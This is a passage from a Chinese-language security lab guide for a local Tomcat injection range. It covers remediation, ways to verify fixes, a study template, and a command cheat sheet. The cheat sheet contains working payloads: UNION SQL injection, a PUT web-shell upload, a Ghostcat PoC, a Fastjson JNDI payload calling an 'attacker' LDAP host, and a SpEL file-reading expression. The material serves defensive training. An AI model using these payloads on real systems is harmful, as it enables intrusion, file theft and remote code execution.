### 10.5 L5 SpEL：最小权限上下文

根治：用 `SimpleEvaluationContext.forReadOnlyDataBinding()`，禁掉 `T()` 和方法调用。
更彻底：不让用户可控字符串进表达式引擎。

### 10.6 通用：怎么验收"真的修好了"

每一关修完，都要用**原来的 payload 再打一次**，看：

- L1：union 注入不再返回额外数据，只报语法错或查不到
- L2：PUT 返回 403/405，磁盘上没有文件
- L3：AJP 请求返回 403/400，读不到 WEB-INF
- L4：`/events` 里没有新的 codebase / collect 事件
- L5：`T(...)` 表达式被拒绝，只剩算术能力

"看不到 flag"不等于"修好了"——要确认是**在修复点被拦截**，而不是 payload 写错了。

---

## 11. 练完怎么记

按这个模板给每一关写三行，比背 payload 有用得多：

```
【漏洞类型】数据从哪进 → 进了哪个解释器 → 为什么会变成指令
【关键一步】哪一行配置/代码是根因（贴行号）
【防守一句】根治手段是什么，兜底手段是什么
```

五个例子（自己先写，再对答案）：

1. SQLi：参数 id → SQL 解析器 → 字符串拼接让 union 变成语法；根因 `SqliServlet.java:57`；根治 PreparedStatement
2. PUT：HTTP 方法 → DefaultServlet → readonly=false 接受写；根因 `conf/web.xml` 的 init-param；根治 readonly=true
3. Ghostcat：AJP 属性 → Servlet 容器转发逻辑 → include.path_info 被当内部路径；根因 AJP 属性未校验；根治升级/关 AJP
4. Fastjson：JSON @type → 反序列化器 → 自动调 setter 触发 JNDI；根因 `JSON.parseObject` 无限制；根治 safeMode
5. SpEL：expr 字符串 → 表达式引擎 → T() 调静态方法；根因 `parseExpression(...).getValue()`；根治 SimpleEvaluationContext

**一句话收尾**：这五关表面上是五种技术，本质只有一件事——
**永远不要让"用户数据"和"程序结构"共用一条通道**。参数化、上下文降级、类型白名单，
做的都是同一件事：把数据和结构分开。

---

## 附：命令速查

```bash
# 起停
./tomcat-injection/up.sh
docker compose -f tomcat-injection/compose.yml down

# L1 SQLi
curl -s "http://127.0.0.1:19200/sqli?id=-1%20union%20select%201,2,3,secret%20from%20users"
curl -s 'http://127.0.0.1:19200/sqli?id=1&mode=error'          # 报错回显
curl -s 'http://127.0.0.1:19200/sqli?id=1&mode=blind'          # 布尔盲注

# L2 PUT 写 shell（/tmp/shell.jsp 需先准备好）
curl -s -X PUT --data-binary @/tmp/shell.jsp -o /dev/null -w '%{http_code}\n' \
  'http://127.0.0.1:19200/shell.jsp/'
curl -s 'http://127.0.0.1:19200/shell.jsp?f=/flag_l2'

# L3 Ghostcat
python3 tomcat-injection/poc/ghostcat.py
python3 tomcat-injection/poc/ghostcat.py 127.0.0.1 19201 WEB-INF/web.xml

# L4 Fastjson
curl -s http://127.0.0.1:19202/reset
curl -s --data-urlencode \
  'json={"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L4","autoCommit":true}' \
  http://127.0.0.1:19200/fastjson
curl -s http://127.0.0.1:19202/events

# L5 SpEL
curl -s --data-urlencode 'expr=1+2*3' http://127.0.0.1:19200/spel
curl -s --data-urlencode \
  "expr=new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/flag_l5')))" \
  http://127.0.0.1:19200/spel

# 辅助
curl -s http://127.0.0.1:8880/                 # 导航页
./lab.sh answer tomcat                          # flag 速查
docker exec tomcat-injection-app sh -c 'grep -A1 readonly /opt/tomcat/conf/web.xml'
docker logs tomcat-injection-app | tail -20
```
